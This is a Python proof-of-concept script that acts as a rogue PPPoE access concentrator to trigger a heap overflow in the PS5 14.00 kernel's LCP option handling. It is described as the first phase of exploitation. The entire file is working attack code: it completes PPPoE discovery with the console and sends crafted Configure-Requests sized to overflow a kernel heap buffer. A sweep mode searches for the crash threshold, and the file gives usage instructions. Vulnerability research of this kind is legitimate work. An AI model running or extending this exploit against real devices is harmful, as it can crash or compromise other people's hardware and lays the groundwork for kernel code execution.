#!/usr/bin/env python3
"""
PS5 14.00 sppp_lcp_RCR heap-overflow trigger harness (kernel-diff finding N1).

Acts as a PPPoE access concentrator on a LAN segment: answers the console's
PADI/PADR to bring up a PPPoE session, then sends a crafted LCP Configure-Request
whose auth-protocol (type 3) options are length-2. The console's sppp_lcp_RCR
(0x806b21b0) allocates a reply buffer sized to the *input* options (malloc(len-4))
but, per option, advances the Nak output by a FIXED 4 bytes while the input
advances by only 2 -> ~2N-byte controlled-size heap overflow (bucket chosen by
the total option length, up to the PPPoE MTU).

Phase 1 of exploitation: confirm the bug fires on 14.00 (kernel panic / reboot).
Stdlib only. Must run as root (AF_PACKET). Point the console's network to PPPoE.

Usage:
  sudo python3 trigger.py --iface enp11s0 --n 400 [--target e8:6e:3a:06:1d:43]
  sudo python3 trigger.py --iface enp11s0 --dry   # build+print frames, no send
"""
import argparse, socket, struct, sys, time

ETH_P_ALL = 0x0003
ETHERTYPE_DISC = 0x8863   # PPPoE Discovery
ETHERTYPE_SESS = 0x8864   # PPPoE Session
BCAST = b"\xff\xff\xff\xff\xff\xff"

# PPPoE discovery codes
PADI, PADO, PADR, PADS, PADT = 0x09, 0x07, 0x19, 0x65, 0xa7
# PPPoE tags
TAG_SVCNAME, TAG_ACNAME, TAG_HOSTUNIQ, TAG_ACCOOKIE = 0x0101, 0x0102, 0x0103, 0x0104
# PPP protocols / LCP
PPP_LCP = 0xc021
LCP_CONFREQ, LCP_CONFACK, LCP_CONFNAK, LCP_CONFREJ = 1, 2, 3, 4
LCP_TERMREQ, LCP_TERMACK, LCP_ECHOREQ, LCP_ECHOREP = 5, 6, 9, 10

SESSION_ID = 0x0001


def mac_bytes(s):
    return bytes(int(x, 16) for x in s.split(":"))


def mac_str(b):
    return ":".join("%02x" % x for x in b)


def iface_mac(iface):
    with open("/sys/class/net/%s/address" % iface) as f:
        return mac_bytes(f.read().strip())


def eth(dst, src, etype, payload):
    return dst + src + struct.pack("!H", etype) + payload


def tlv(t, v=b""):
    return struct.pack("!HH", t, len(v)) + v


def pppoe_disc(code, sid, tags):
    return struct.pack("!BBHH", 0x11, code, sid, len(tags)) + tags


def pppoe_sess(sid, ppp_payload):
    return struct.pack("!BBHH", 0x11, 0x00, sid, len(ppp_payload)) + ppp_payload


def lcp(code, ident, data):
    return struct.pack("!BBH", code, ident, 4 + len(data)) + data


def build_overflow_options(n, optlen):
    """n short auth-protocol (type 3) options + a valid MRU terminator."""
    opt = (bytes([3, optlen])) * n            # 03 02 repeated -> fixed-4 nak each
    opt += bytes([1, 4, 0x05, 0xdc])          # MRU 1500 (valid terminator)
    return opt


def parse_disc_tags(payload):
    tags, off = {}, 6
    while off + 4 <= len(payload):
        t, l = struct.unpack("!HH", payload[off:off + 4])
        tags[t] = payload[off + 4:off + 4 + l]
        off += 4 + l
    return tags


class Harness:
    def __init__(self, iface, n, optlen, target, ident, seq=None, delay=0.5):
        self.iface = iface
        self.n = n
        self.optlen = optlen
        self.src = iface_mac(iface)
        self.dst = mac_bytes(target) if target else None
        self.ident = ident
        self.s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
        self.s.bind((iface, 0))
        self.s.settimeout(None)   # block indefinitely: wait for the console's PADI however long setup takes
        self.hostuniq = b""
        self.svcname = b""
        self.seq = seq
        self.delay = delay

    def send(self, frame, what):
        self.s.send(frame)
        print("[>] %-10s %d bytes -> %s" % (what, len(frame), mac_str(self.dst or BCAST)))

    def send_pado(self):
        tags = tlv(TAG_SVCNAME, self.svcname) + tlv(TAG_ACNAME, b"isp") + tlv(TAG_ACCOOKIE, b"\x00" * 16)
        if self.hostuniq:
            tags += tlv(TAG_HOSTUNIQ, self.hostuniq)
        self.send(eth(self.dst, self.src, ETHERTYPE_DISC, pppoe_disc(PADO, 0, tags)), "PADO")

    def send_pads(self):
        tags = tlv(TAG_SVCNAME)
        if self.hostuniq:
            tags += tlv(TAG_HOSTUNIQ, self.hostuniq)
        self.send(eth(self.dst, self.src, ETHERTYPE_DISC, pppoe_disc(PADS, SESSION_ID, tags)), "PADS")

    def send_lcp(self, code, ident, data):
        ppp = struct.pack("!H", PPP_LCP) + lcp(code, ident, data)
        self.send(eth(self.dst, self.src, ETHERTYPE_SESS, pppoe_sess(SESSION_ID, ppp)), "LCP c=%d" % code)

    def send_overflow(self, n):
        opts = build_overflow_options(n, self.optlen)
        buf_sz = len(opts)                 # malloc(len-4) uses this (len = 4 + buf_sz, then -4)
        out_sz = 4 * n + 4                 # fixed-4 per short opt + MRU passthrough(~4)
        print("[*] OVERFLOW conf-req: n=%d optlen=%d buf=malloc(%d) out~=%d overflow~=%d bytes"
              % (n, self.optlen, buf_sz, out_sz, out_sz - buf_sz))
        self.send_lcp(LCP_CONFREQ, self.ident, opts)

    def fire(self):
        if self.seq:
            for n in self.seq:
                print("[seq] ==== firing N=%d (last N printed before the reboot = crash threshold) ====" % n)
                self.send_overflow(n)
                time.sleep(self.delay)
        else:
            self.send_overflow(self.n)

    def frames(self):
        while True:
            data = self.s.recv(65535)
            if len(data) < 14:
                continue
            dst, src, etype = data[0:6], data[6:12], struct.unpack("!H", data[12:14])[0]
            if etype in (ETHERTYPE_DISC, ETHERTYPE_SESS):
                yield etype, src, data[14:]

    def run(self):
        print("[*] iface=%s host_mac=%s n=%d optlen=%d" % (self.iface, mac_str(self.src), self.n, self.optlen))
        if self.dst:
            print("[*] target fixed = %s (will still honor live PADI)" % mac_str(self.dst))
        print("[*] waiting for PADI (set the console network to PPPoE now)...")
        armed = False
        for etype, src, payload in self.frames():
            if etype == ETHERTYPE_DISC and len(payload) >= 6:
                code = payload[1]
                tags = parse_disc_tags(payload)
                if TAG_HOSTUNIQ in tags:
                    self.hostuniq = tags[TAG_HOSTUNIQ]
                if TAG_SVCNAME in tags:
                    self.svcname = tags[TAG_SVCNAME]
                if code == PADI:
                    self.dst = src
                    print("[<] PADI from %s" % mac_str(src))
                    self.send_pado()
                elif code == PADR:
                    self.dst = src
                    print("[<] PADR from %s -> session up" % mac_str(src))
                    self.send_pads()
                    time.sleep(0.05)
                    self.fire()                    # fire (or N-sweep) immediately after session
                    armed = True
                elif code == PADT:
                    print("[<] PADT (console tore down session)")
            elif etype == ETHERTYPE_SESS and self.dst and src == self.dst:
                if len(payload) < 6:
                    continue
                proto = struct.unpack("!H", payload[0:2])[0]
                if proto != PPP_LCP:
                    continue
                code, ident = payload[2], payload[3]
                if code == LCP_CONFREQ:
                    # ack the console's own conf-req to keep LCP progressing, then re-fire
                    opts = payload[6:6 + struct.unpack("!H", payload[4:6])[0] - 4]
                    self.send_lcp(LCP_CONFACK, ident, opts)
                    if armed and not self.seq:
                        self.send_overflow(self.n)
                elif code == LCP_ECHOREQ:
                    self.send_lcp(LCP_ECHOREP, ident, payload[6:])


def dry_run(n, optlen, ident):
    opts = build_overflow_options(n, optlen)
    ppp = struct.pack("!H", PPP_LCP) + lcp(LCP_CONFREQ, ident, opts)
    sess = pppoe_sess(SESSION_ID, ppp)
    print("[dry] options(%d bytes): %s" % (len(opts), opts[:32].hex() + ("..." if len(opts) > 32 else "")))
    print("[dry] lcp conf-req len field = %d" % (4 + len(opts)))
    print("[dry] pppoe session payload = %d bytes; malloc(len-4) = %d; nak out ~= %d; overflow ~= %d"
          % (len(sess), len(opts), 4 * n + 4, 4 * n + 4 - len(opts)))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", default="enp11s0")
    ap.add_argument("--n", type=int, default=400, help="number of short auth-proto options")
    ap.add_argument("--optlen", type=int, default=2, help="length byte of each type-3 option (2 = smash)")
    ap.add_argument("--target", default="", help="console MAC (optional; PADI learns it live)")
    ap.add_argument("--ident", type=int, default=0x41, help="LCP identifier byte")
    ap.add_argument("--dry", action="store_true", help="build+print frames, do not send")
    ap.add_argument("--seq", default="", help="comma N-list, one conf-req each in a session (find crash threshold)")
    ap.add_argument("--delay", type=float, default=0.5, help="seconds between sequenced fires")
    a = ap.parse_args()
    if a.dry:
        dry_run(a.n, a.optlen, a.ident)
        return
    seq = [int(x) for x in a.seq.split(",")] if a.seq else None
    Harness(a.iface, a.n, a.optlen, a.target or None, a.ident, seq, a.delay).run()


if __name__ == "__main__":
    main()
